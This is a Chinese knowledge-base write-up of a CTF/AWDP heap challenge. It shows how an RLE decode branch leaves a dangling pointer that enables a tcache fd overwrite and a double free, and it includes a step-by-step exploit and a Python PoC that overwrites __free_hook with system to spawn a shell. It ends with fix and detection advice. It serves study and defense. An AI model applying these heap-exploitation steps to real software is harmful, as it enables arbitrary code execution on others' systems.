---
id: binary-pwn-heap-encoder-rle-decode-stale-ptr-small-upload-uaf-tcache-freehook
title: AWDP encoder：RLE decode 小结果分支不更新 st.ptr 留悬垂指针，≤16 字节上传写穿悬垂 chunk 覆写 tcache fd，double free 后打 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: rle-decode-stale-ptr-small-upload-uaf-tcache-freehook
tags:
- pwn
- heap
- ctf
- awdp
- uaf
- double-free
- tcache
- free-hook
- rle
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1040
  verified_at: '2026-12-10T12:17:39+08:00'
  notes: 已对照原文全文与3张图片核对：decode 小结果分支不更新 st.ptr 的 UAF、size<=16 上传写悬垂 chunk、增长路径二次 free、tcache/unsorted 泄漏与 __free_hook 收尾均与原文一致；PoC 基于原文 exp 归纳，未本机复跑；无来源/作者泄漏字段，affected_versions 原文未标注故留空
url: /docs/binary/pwn/heap/binary-pwn-heap-encoder-rle-decode-stale-ptr-small-upload-uaf-tcache-freehook/
draft: false
kb_aliases:
- 18届软件攻防赛 encoder
- AWDP encoder pwn
- RLE 解码 UAF
- 小尺寸上传写悬垂指针
- tcache fd 覆写 __free_hook
---

## 一句话结论

菜单式「文件存储 + RLE 编解码」堆题里，decode 在解码结果 ≤0x10 时只把数据 memcpy 回结构体内联缓冲并 free 新分配的块，却不更新结构体内的 `st.ptr`，把它留成指向已释放 chunk 的悬垂指针；同时 upload 的 `size≤0x10` 分支又把 `st.ptr` 当读入地址、`st.size < size` 的增长分支还会对同一 `st.ptr` 再 free 一次，于是一个索引既能把 16 字节受控数据写进已释放 chunk（覆写 tcache/fastbin fd），又能制造 double free；借此做出同 chunk 多别名、泄漏堆与 libc，最后把 tcache fd 改到 `__free_hook` 写入 `system`，free 内容为 `/bin/sh` 的块即 getshell。

## 原理

- **结构体双表示混用**：`struct { int size; char data[16]; void *ptr; }`（0x20 字节，位于 .bss）。小数据本应留在内联 `data`，大数据用 `ptr` 指向堆块。但 upload 在 `size≤0x10` 时仍以 `st[idx].ptr` 为 read 目标（原文分析中修补后的服务仍保留这一路径），语义上越过 `data[]`、直接写进堆块前 16 字节。
- **decode 留下悬垂指针（UAF）**：decode 先把内容解码进新 `malloc` 的块；若原 `st[idx].size > 0x10`，先 `free(st[idx].ptr)` 释放旧块；接着若解码结果 `v4 ≤ 0x10`，只做 `memcpy(st[idx].data, new, v4); free(new);`，`st[idx].ptr` 既不指向新块也不清空，仍指向刚被 free 的旧块 → 悬垂。
- **小尺寸上传 = 对已释放 chunk 的 16 字节写**：之后的 `size≤0x10` upload 以该悬垂 `ptr` 为写入地址，正好覆盖已释放 chunk 的前 16 字节。glibc（<2.32 无 safe-linking）tcache/fastbin 链的 fd 就在块首，16 字节足以改写 fd、把下一次同尺寸分配导向任意地址。
- **增长路径 = 二次 free**：`size>0x10` 且 `st[idx].size`（此时为 `v4≤0x10`，非 0）`< size` 时，代码执行 `free(st[idx].ptr); st[idx].ptr = malloc(size);`——对悬垂指针再 free 一次，同一 chunk 被释放两次。若第一次释放时 tcache 已满、块进了 fastbin，fastbin 的重复检查只看链头（fasttop），中间插入其它 free 就能绕过并制造 fastbin dup。
- **别名与泄漏**：double free 后重复申请同尺寸可让两个索引拿到同一 chunk（或让悬垂索引读出别的块内容）；show 输出块内容中的 tcache fd 得堆地址；再把大块 free 进 unsorted bin，其 fd/bk 为 main_arena 指针，经悬垂 show 读出得 libc 基址。
- **`__free_hook` → `system`**：小尺寸上传把 tcache fd 改成 `__free_hook`，连续两次同尺寸 malloc，第二次返回 `__free_hook` 并写入 `system`；最后 free 一个内容为 `/bin/sh` 的块，`__libc_free` 调用 `__free_hook` → `system("/bin/sh")`。glibc ≥2.34 移除 `__free_hook`，该收尾失效。

## 触发条件

- 程序提供 add/upload（可控 size 与内容）、show、free、decode（RLE 等自解析格式）等菜单，结构体把 ≤16 字节内联数据与堆指针混用。
- decode 在「释放旧 ptr」之后存在「结果 ≤0x10 只处理新 buffer、不更新 `st.ptr`」的分支（悬垂指针）。
- upload 的 `size≤0x10` 路径以 `st.ptr` 为写目标且不校验指针有效性；size 增长路径在 `free(st.ptr)` 前也不复核有效性。
- 有 show 能读出结构体/悬垂块内容用于泄漏；同尺寸块可 free ≥7 次填满 tcache，使后续释放落入 fastbin，从而绕开 fasttop 检查完成 double free。
- 目标 libc 仍导出 `__free_hook`（glibc < 2.34），且题目二进制与该 libc 配套。

## 利用步骤

1. **堆布局**：申请一组 0x68 块（如索引 0x10–0x16），free 其中 7 个填满 0x70 tcache；再准备 0、1、3 等块。对目标索引 2 上传以 `RLE\n` 开头、解码结果为 9（≤0x10）的载荷，并在载荷后布置 0x31/0x71 等伪 chunk size 字段，供后续 fd 指向堆内伪块时通过 size 检查。
2. **decode 触发 UAF**：`decode(2)` → 旧 `st[2].ptr` 被 free；解码结果 ≤0x10 → 数据写回 `.data`、free 新块，`st[2].ptr` 悬垂且 `st[2].size=9`。
3. **增长上传二次 free**：`add(2, 0x100, ...)` → 因 9 < 0x100，先 `free(st[2].ptr)` 对同一 chunk 再释放一次（double free），再 malloc(0x100) 并读入。
4. **小尺寸写/别名**：重排 0x68 分配，使两个索引的 `ptr` 指向同一 chunk；用 `size≤0x10` 的 upload 向悬垂 chunk 前 16 字节写 8–16 字节，覆写 tcache fd（原文指向堆内 +0x620 的伪块）。对另一索引 decode 后 `show`，从输出尾部读出 tcache fd → 堆地址。
5. **libc 泄漏**：free 一对小块后 `add(1, 0x500, ...)` 申请大块并释放进 unsorted bin，再经悬垂索引 `show` 读 fd/bk（main_arena 指针），减去固定偏移得 libc 基址。
6. **`__free_hook`**：小尺寸 upload 把 tcache fd 改为 `__free_hook`；连续 add 两个 0x68 块，第二个落到 `__free_hook` 处写入 `system`；再 `add(9, 0x50, b'/bin/sh\x00')` 后 `free(9)` → shell。

## PoC

```python
# 解码载荷：magic + 计数 + RLE 数据 + 结果长度 9（≤0x10）
payload = b'RLE\n' + p32(4) + b'\x03\x01\x03\x02' + p32(9)

for i in range(7): add(0x10+i, 0x68, b'a'*0x68)   # 0x70 堆布局
add(0); add(1)
add(2, 0x68, payload + b'a'*0x10 + p64(0x31) + p64(0x71) + b'a'*0x40)
add(3)
for i in range(7): free(0x10+i)                   # 填满 tcache
free(0); free(1)

decode(2)                  # 旧 ptr 被 free、结果 ≤0x10，st.ptr 悬垂
free(3)
add(2, 0x100, b'a'*0x100)  # st.size < size → free(st.ptr) 二次释放
free(2)

# 中段重排略：decode(3) 后 show(0) 读 tcache fd 得 heap；再用 ≤16B 上传写 fd
decode(3); show(0); heap = u64(recv(8)) - 0x10
add(3, 0x10, p64(heap + 0x620) + p64(0))

free(1); free(0x17)
add(1, 0x500, b'a'*0x500); show(0)
libc = u64(recv(8)) - 0x1eccb0           # 偏移对应该题 libc 的 main_arena 位置

add(0x16, 8, p64(libc + 0x1eee48))       # tcache fd → __free_hook
add(7, 0x68, b'a'*0x68)
add(8, 0x68, p64(libc + 0x52290))        # 第二次分配落到 __free_hook 写 system
add(9, 0x50, b'/bin/sh\x00'); free(9)
```

原文 exp 给出的 libc 偏移（泄漏值 -0x1eccb0、`__free_hook` +0x1eee48、`system` +0x52290）只对应该题使用的 libc，复现需换成实际 libc 的偏移；中段重排细节依赖题目堆状态，PoC 未在本机复跑。

## 变体与关联

- [[ctf-pwn-rle-decode-forged-length-sum-chunk-size-overlap-freehook]]：同一套「encoder」RLE 菜单程序的另一条利用链——伪造文件内压缩长度与 ASCII 和校验让 decode 越界写、改大下一 chunk size 造 overlap；与本卡「decode 小结果分支残留指针 + 小尺寸上传写穿」的根因和原语均不同，可对照同一程序的多个攻击面。
- [[binary-pwn-heap-delete-compaction-stale-slot-fastbin-dup]]：另一条「程序自身留下多个指向同一 chunk 的槽位」→ double free/fastbin dup 的路线，可与本卡「对悬垂指针重复 free」对照。
- [[binary-pwn-heap-global-freed-flag-offbyone-double-free]]：用越界字节重置「已释放」标志造成的二次 free，同属程序自身缺陷触发的重复释放。
- [[binary-pwn-heap-glibc231-fastbin-stash-tcache-freehook-system]]、[[binary-pwn-heap-glibc231-tcache-key-clear-repeated-free-freehook]]：同为 tcache/fastbin 倒灌 + `__free_hook`→system 收尾，可比对版本差异与绕过手段。
- 变体：tcache 未满时重复 free 会触发 tcache key 检查（glibc ≥2.29），本题先把 tcache 填满、把块挤进 fastbin 绕开；glibc ≥2.32 tcache fd 有 safe-linking，需先泄漏堆地址再异或；glibc ≥2.34 无 `__free_hook`，需改打 exit_funcs/IO_FILE。
- 边界：decode 的 ≤0x10 分支若把 `st.ptr` 置空/指向有效块，或 upload 小尺寸写 `data[]` 并做长度校验，整条链断开。

## 检测与防御

- 修复：decode 的 ≤0x10 分支处理完新 buffer 后必须更新/清空 `st.ptr`，保证 size 与 ptr 的双表示一致；upload 的 `size≤0x10` 分支应写入 `st.data` 并严格限制在 16 字节内，不得以 `st.ptr` 为读入地址；所有 free 后立即清指针，free 前校验指针仍有效。
- 加固：升级到带 safe-linking（≥2.32）并移除 hook（≥2.34）的 glibc；PIE + Full RELRO + Canary + NX。
- 检测（CTF/样本）：同一索引两次 free、tcache/fastbin fd 指向 libc 或非堆地址、`__free_hook` 被改写、decode 后结构体指针未清，均可在调试器或堆检查器（MALLOC_CHECK_、ASan）中观察到。
